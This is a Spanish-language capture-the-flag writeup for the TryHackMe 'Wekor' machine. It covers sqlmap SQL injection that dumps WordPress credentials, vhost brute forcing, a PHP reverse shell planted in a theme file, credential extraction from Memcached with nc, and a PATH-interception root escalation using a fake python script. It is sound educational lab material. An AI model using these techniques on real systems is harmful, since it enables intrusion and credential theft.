# Writeup: Wekor (TryHackMe)

* **Dificultad:** Media
* **Plataforma:** TryHackMe
* **Fecha:** 27 de noviembre de 2026

> **Disclaimer:** Este writeup ha sido creado con fines estrictamente educativos y para documentar mi proceso de aprendizaje en entornos de laboratorio controlados (CTF). No me hago responsable del uso indebido de esta información.

---

## Resumen

La máquina **Wekor** presenta un vector de entrada a través de un **SQL Injection** en un formulario de cupones, lo que permite extraer credenciales de WordPress. Tras obtener acceso al panel de administración, se logra una *reverse shell* modificando el código de un tema. Finalmente, la escalada de privilegios se consigue mediante un movimiento lateral (usando credenciales expuestas en Memcached) y un **PATH Interception** sobre un binario vulnerable.

---

## Fase 1: Reconocimiento y Enumeración

Comenzamos añadiendo el dominio a nuestro archivo '/etc/hosts':

``
echo "10.67.133.10 wekor.thm" | sudo tee -a /etc/hosts
``

<img width="354" height="59" alt="image" src="https://github.com/user-attachments/assets/2f29042f-76ac-4dcc-ba95-f73e9ae219cd" />

Un escaneo con nmap revela varios puertos abiertos, destacando el 80 (HTTP), 22 (SSH) y algunos servicios internos que exploraremos más adelante.
<img width="1112" height="373" alt="image" src="https://github.com/user-attachments/assets/12d8da1f-29e8-4f16-bef6-3d21921831a0" />

Al revisar el puerto 80, el archivo robots.txt nos oculta algunas rutas. La más interesante es /comingreallysoon, la cual nos revela que el sitio web principal se encuentra en el directorio /it-next.

<img width="643" height="242" alt="image" src="https://github.com/user-attachments/assets/df8b1060-451e-4b65-8999-ae1266ce5127" />
<img width="728" height="136" alt="image" src="https://github.com/user-attachments/assets/0163b034-e744-460a-92f3-5ae7d9aea0d7" />

## Fase 2: Explotación Web (SQL Injection)
Dentro de /it-next, encontramos una tienda online. Al añadir un producto al carrito y llegar al checkout, observamos un campo para introducir cupones de descuento.
<img width="1362" height="491" alt="image" src="https://github.com/user-attachments/assets/c62c407a-bc4f-4f6b-b5b5-b4e207625331" />

1. Capturando la petición
Usando Burp Suite, interceptamos la petición POST que se genera al aplicar un cupón (coupon_code=123). Guardamos esta petición en un archivo local (coupon_req.txt).
<img width="675" height="299" alt="image" src="https://github.com/user-attachments/assets/a110be54-cf32-4c99-a217-20dbfc9e41d2" />

2. SQLMap

Al pasarle la petición a sqlmap, este confirma que el parámetro es vulnerable (Time-Based Blind y UNION query).
```
sqlmap -r coupon_req.txt --batch
```

<img width="1061" height="120" alt="image" src="https://github.com/user-attachments/assets/78e41e92-a781-4a24-8d3c-18758587983e" />

Tras enumerar, encontramos la base de datos wordpress y la tabla wp_users. Volcamos las credenciales:
```
sqlmap -r coupon_req.txt --batch --dbs
```

<img width="257" height="123" alt="image" src="https://github.com/user-attachments/assets/286a0721-8b94-48be-8efd-d8d75ee86062" />

```
sqlmap -r coupon_req.txt --batch -D wordpress -T wp_users --dump
```

<img width="1557" height="247" alt="image" src="https://github.com/user-attachments/assets/12362863-9583-42c6-89a7-791356b6f275" />
Resultado: Obtenemos el hash/contraseña del usuario wp_yura.

## Fase 3: Acceso Inicial (WordPress)
Con las credenciales obtenidas, accedemos al panel de administración de WordPress. Notamos que el sitio estaba alojado en un subdominio oculto obtenido al aplicar fuerza bruta a vhosts con gobuster (site.wekor.thm/wordpress/), el cual añadimos a nuestro /etc/hosts.
```
 gobuster vhost -u http://wekor.thm -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-110000.txt --append-domain
```

<img width="562" height="76" alt="image" src="https://github.com/user-attachments/assets/7a1c39da-6e0f-4804-8248-8b2db1619a23" />


Iniciamos sesión y vamos al Editor de Temas (Appearance > Theme Editor). Seleccionamos el archivo 404.php, borramos su contenido y pegamos una reverse shell en PHP (Pentestmonkey).
<img width="1687" height="934" alt="image" src="https://github.com/user-attachments/assets/fbd5b800-cf03-426b-9768-86a56b3facb0" />

Iniciamos un listener en nuestra máquina atacante:
```
nc -lvnp 4444
```

Al visitar la URL del archivo modificado en el navegador, obtenemos una shell como el usuario www-data.
<img width="890" height="182" alt="image" src="https://github.com/user-attachments/assets/d0563797-3a7f-4628-8a41-5b16d77bb569" />

## Fase 4: Movimiento Lateral y Escalada de Privilegios
1. Enumeración local y Memcached
Como www-data, ejecutamos ss -tulpn y descubrimos que el puerto 11211 (Memcached) estaba escuchando localmente. Memcached a menudo contiene datos almacenados en texto claro.
<img width="677" height="294" alt="image" src="https://github.com/user-attachments/assets/d462b230-4868-4d4c-af55-38792f1c4d45" />

# Volcar los ítems en caché

`echo "stats items" | nc 127.0.0.1 11211`

<img width="492" height="264" alt="image" src="https://github.com/user-attachments/assets/3402fbd3-7fca-462f-86be-6cd58eb8f63e" />

para ver las claves específicas usamos 
```
echo "stats cachedump 1 0" | nc 127.0.0.1 11211
```
<img width="407" height="120" alt="image" src="https://github.com/user-attachments/assets/7a09a3de-157e-43f8-9900-553f13e2f278" />

# Extraer credenciales
`echo "get username" | nc 127.0.0.1 11211`

<img width="503" height="84" alt="image" src="https://github.com/user-attachments/assets/b409a0ec-7b21-4703-82ba-56e23526084c" />

`echo "get password" | nc 127.0.0.1 11211`

<img width="1242" height="204" alt="image" src="https://github.com/user-attachments/assets/72f3c03a-7d38-4208-9a3a-252219470501" />

**Resultado: Obtenemos las credenciales del usuario local Orka.**

2. Acceso como Orka
Hacemos un cambio de usuario en la terminal e introducimos la contraseña obtenida:

`su Orka`

Ya como el usuario Orka, el primer paso lógico es buscar la flag de usuario, la cual suele estar en el directorio home:
```
cat /home/Orka/user.txt
```
<img width="1018" height="93" alt="image" src="https://github.com/user-attachments/assets/a442eedf-4c54-4467-b77f-2a0fed9ce31a" />

3. Escalada a Root (PATH Interception)

Como el usuario `Orka`, revisamos nuestros privilegios con `sudo`:
```
sudo -l
```
<img width="762" height="135" alt="image" src="https://github.com/user-attachments/assets/e1f87baf-5ca1-4d7d-bee5-91df98fc76a5" />

El resultado nos muestra que podemos ejecutar el binario /home/Orka/Desktop/bitcoin como root. Además, observamos que sudo aplica un secure_path que incluye directorios como /usr/local/sbin y /usr/sbin.

Al analizar el binario bitcoin con strings, descubrimos que internamente llama a un intérprete de Python sin usar una ruta absoluta:

<img width="762" height="135" alt="image" src="https://github.com/user-attachments/assets/233e88e6-dc6c-45a0-9e8f-1674add78b24" />

Aprovechando que el usuario Orka tenía permisos de escritura en el directorio /usr/sbin (el cual está dentro del secure_path de sudo), creamos un archivo ejecutable malicioso llamado python. 
De esta forma, cuando el binario intente buscar a python, el sistema encontrará nuestro script primero.
```
# Nos movemos al directorio del sistema donde tenemos permisos
cd /usr/sbin

# Creamos el falso "python" que lanzará una shell
echo -e '#!/bin/bash\n/bin/bash' > python

# Le damos permisos de ejecución
chmod +x python
```
<img width="546" height="99" alt="image" src="https://github.com/user-attachments/assets/1b3e6785-8142-489b-a0de-1e92846f583d" />

Finalmente, volvemos al directorio del binario y lo ejecutamos con sudo:
```
cd /home/Orka/Desktop
sudo ./bitcoin
```
El binario nos pide la contraseña, introducimos password, elegimos transferir 5 bitcoins, y en el momento en que el binario intenta llamar a python, ejecuta nuestro script malicioso heredando los privilegios de root:
<img width="542" height="281" alt="image" src="https://github.com/user-attachments/assets/f39730fd-dec1-4720-b3c8-166d9c8f28d8" />

Finalmente, como usuarios con máximos privilegios, accedemos al directorio /root para leer la flag final de la máquina:
```
root@osboxes:~/Desktop# cat /root/root.txt
```
<img width="1502" height="184" alt="image" src="https://github.com/user-attachments/assets/797b79b6-aaf1-462f-9a4d-4583c61b1a93" />
